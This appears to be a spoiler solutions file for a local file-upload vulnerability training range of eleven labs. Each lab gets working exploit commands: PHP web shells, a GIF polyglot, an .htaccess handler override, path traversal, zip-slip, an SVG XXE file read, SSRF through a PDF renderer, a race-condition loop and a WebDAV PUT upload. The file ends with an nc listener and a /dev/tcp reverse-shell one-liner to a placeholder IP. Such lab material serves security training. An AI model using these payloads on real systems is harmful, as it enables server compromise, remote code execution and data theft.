# SOLUTIONS — File Upload range (spoilers)

All commands assume the app at `http://127.0.0.1:8080`. Flags are random for every new container, so they're not listed here: each lab says where its flag comes from.

A reusable web shell:

```bash
printf '%s' '<?php system($_GET["cmd"]); ?>' > sh.php
```

| # | App | Intended bug | Flag source |
|---|-----|--------------|-------------|
| 1 | PixelFrame | client-side-only validation | `/flags/clientside.flag` (RCE) |
| 2 | MemeForge | trusts the request `Content-Type` | `/flags/contenttype.flag` (RCE) |
| 3 | CareerDrop | extension blacklist (misses `.phtml`) | `/flags/extension.flag` (RCE) |
| 4 | SnapID | magic-byte check → polyglot | `/flags/magic.flag` (RCE) |
| 5 | DriveNest | path traversal via "save as" name | `/flags/traversal.flag` (RCE) |
| 6 | HostBay | `.htaccess` override (`AddType`) | `/flags/htaccess.flag` (RCE) |
| 7 | InvoiceForge | SSRF via server-side PDF render | internal endpoint token |
| 8 | VectorLab | XXE in SVG parsing | `/flags/svgxxe.flag` (file read) |
| 9 | SafeVault | race: upload-then-delete window | `/flags/race.flag` (RCE) |
| 10 | BulkPix | zip-slip (unsanitised entry names) | `/flags/zipslip.flag` (RCE) |
| 11 | DevShare | WebDAV `PUT` write + execute | `/flags/putdav.flag` (RCE) |

---

### 1 · PixelFrame — client-side only
The only check runs in the browser. Send a PHP file straight to the server:
```bash
curl -F 'photo=@sh.php' http://127.0.0.1:8080/u_clientside/
curl 'http://127.0.0.1:8080/u_clientside/store/sh.php?cmd=cat+/flags/clientside.flag'
```

### 2 · MemeForge — Content-Type
The server believes the part's declared MIME type. Lie about it:
```bash
curl -F 'file=@sh.php;type=image/png' http://127.0.0.1:8080/u_contenttype/
curl 'http://127.0.0.1:8080/u_contenttype/store/sh.php?cmd=cat+/flags/contenttype.flag'
```

### 3 · CareerDrop — extension blacklist
The denylist blocks `.php`, `.php5`, `.phar`… but not `.phtml` (which executes here).
Fuzz with PayloadsAllTheThings `Extension PHP/extensions.lst` (Burp Intruder / ffuf); the
hit is `.phtml`:
```bash
curl -F 'cv=@sh.php;filename=cv.phtml' http://127.0.0.1:8080/u_extension/
curl 'http://127.0.0.1:8080/u_extension/store/cv.phtml?cmd=cat+/flags/extension.flag'
```

### 4 · SnapID — magic bytes (polyglot)
It reads the real leading bytes. Prepend a GIF header, keep a `.php` name:
```bash
printf '%s' 'GIF89a;<?php system($_GET["cmd"]);?>' > snap.php
curl -F 'snap=@snap.php' http://127.0.0.1:8080/u_magic/
curl 'http://127.0.0.1:8080/u_magic/store/snap.php?cmd=cat+/flags/magic.flag'
```

### 5 · DriveNest — path traversal (save-as)
The **Save as** field builds the destination path unsanitised. Walk out of `store/` onto the
theme file the app `include`s on every render. Use a shell that stays quiet when `cmd` is
empty so the page keeps rendering:
```bash
printf '%s' '<?php if(!empty($_GET["cmd"])) system($_GET["cmd"]); ?>' > skin.php
curl -F 'doc=@skin.php' --form-string 'save_as=../theme/skin.php' http://127.0.0.1:8080/u_traversal/
curl 'http://127.0.0.1:8080/u_traversal/?cmd=cat+/flags/traversal.flag'
```

### 6 · HostBay — .htaccess override
Scripts are blocked, but `.htaccess` and images aren't. Map `.jpg` to the PHP handler, then
upload a `.jpg` web shell:
```bash
printf '%s\n' 'AddType application/x-httpd-php .jpg' > dot.htaccess
printf '%s' '<?php system($_GET["cmd"]); ?>' > shell.jpg
curl -F 'asset=@dot.htaccess;filename=.htaccess' http://127.0.0.1:8080/u_htaccess/
curl -F 'asset=@shell.jpg' http://127.0.0.1:8080/u_htaccess/
curl 'http://127.0.0.1:8080/u_htaccess/store/shell.jpg?cmd=cat+/flags/htaccess.flag'
```

### 7 · InvoiceForge — SSRF → PDF
The **Notes** field is dropped raw into HTML that `wkhtmltopdf` renders server-side. Make the
renderer fetch the loopback-only internal endpoint; the token lands in the PDF:
```bash
curl -s http://127.0.0.1:8080/u_ssrfpdf/ \
  --data 'build=1' --data 'bill_to=x' --data 'item=y' --data 'price=z' \
  --data-urlencode 'notes=<iframe src="http://127.0.0.1:8080/u_ssrfpdf/internal.php" width=600 height=140></iframe>'
# open the returned /u_ssrfpdf/store/invoice_*.pdf — the billing_token is the flag
```

### 8 · VectorLab — SVG XXE
The "optimiser" parses the SVG as XML with external entities on, and echoes its text. Read a
local file:
```bash
cat > xxe.svg <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///flags/svgxxe.flag">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
EOF
curl -F 'logo=@xxe.svg' http://127.0.0.1:8080/u_svgxxe/   # flag shows in "Extracted text"
```

### 9 · SafeVault — race condition
A non-image is written first, then deleted ~2s later. Hit it in the window:
```bash
curl -F 'doc=@sh.php;filename=r.php' http://127.0.0.1:8080/u_race/
# fire immediately, in a loop:
while true; do curl -s 'http://127.0.0.1:8080/u_race/store/r.php?cmd=cat+/flags/race.flag'; done
```

### 10 · BulkPix — zip slip
Entry names aren't sanitised before extraction. Craft a zip whose entry walks out of the
extract dir into the web-served folder:
```bash
python3 -c "import zipfile; z=zipfile.ZipFile('slip.zip','w'); z.writestr('../../shell.php','<?php system(\$_GET[\"cmd\"]);?>'); z.close()"
curl -F 'album=@slip.zip' http://127.0.0.1:8080/u_zipslip/
curl 'http://127.0.0.1:8080/u_zipslip/shell.php?cmd=cat+/flags/zipslip.flag'
```

### 11 · DevShare — WebDAV PUT
`OPTIONS` shows `PUT` is allowed. Write a `.php` with the method itself, then run it:
```bash
curl -X OPTIONS -i http://127.0.0.1:8080/u_putdav/files/          # Allow: ... PUT
curl -X PUT --data-binary @sh.php http://127.0.0.1:8080/u_putdav/files/shell.php
curl 'http://127.0.0.1:8080/u_putdav/files/shell.php?cmd=cat+/flags/putdav.flag'
```

---

**From web shell to reverse shell** (any RCE lab): start `nc -lvnp 443`, then
`?cmd=bash -c 'bash -i >%26 /dev/tcp/YOUR_IP/443 0>%261'` (URL-encode the `&` as `%26`).
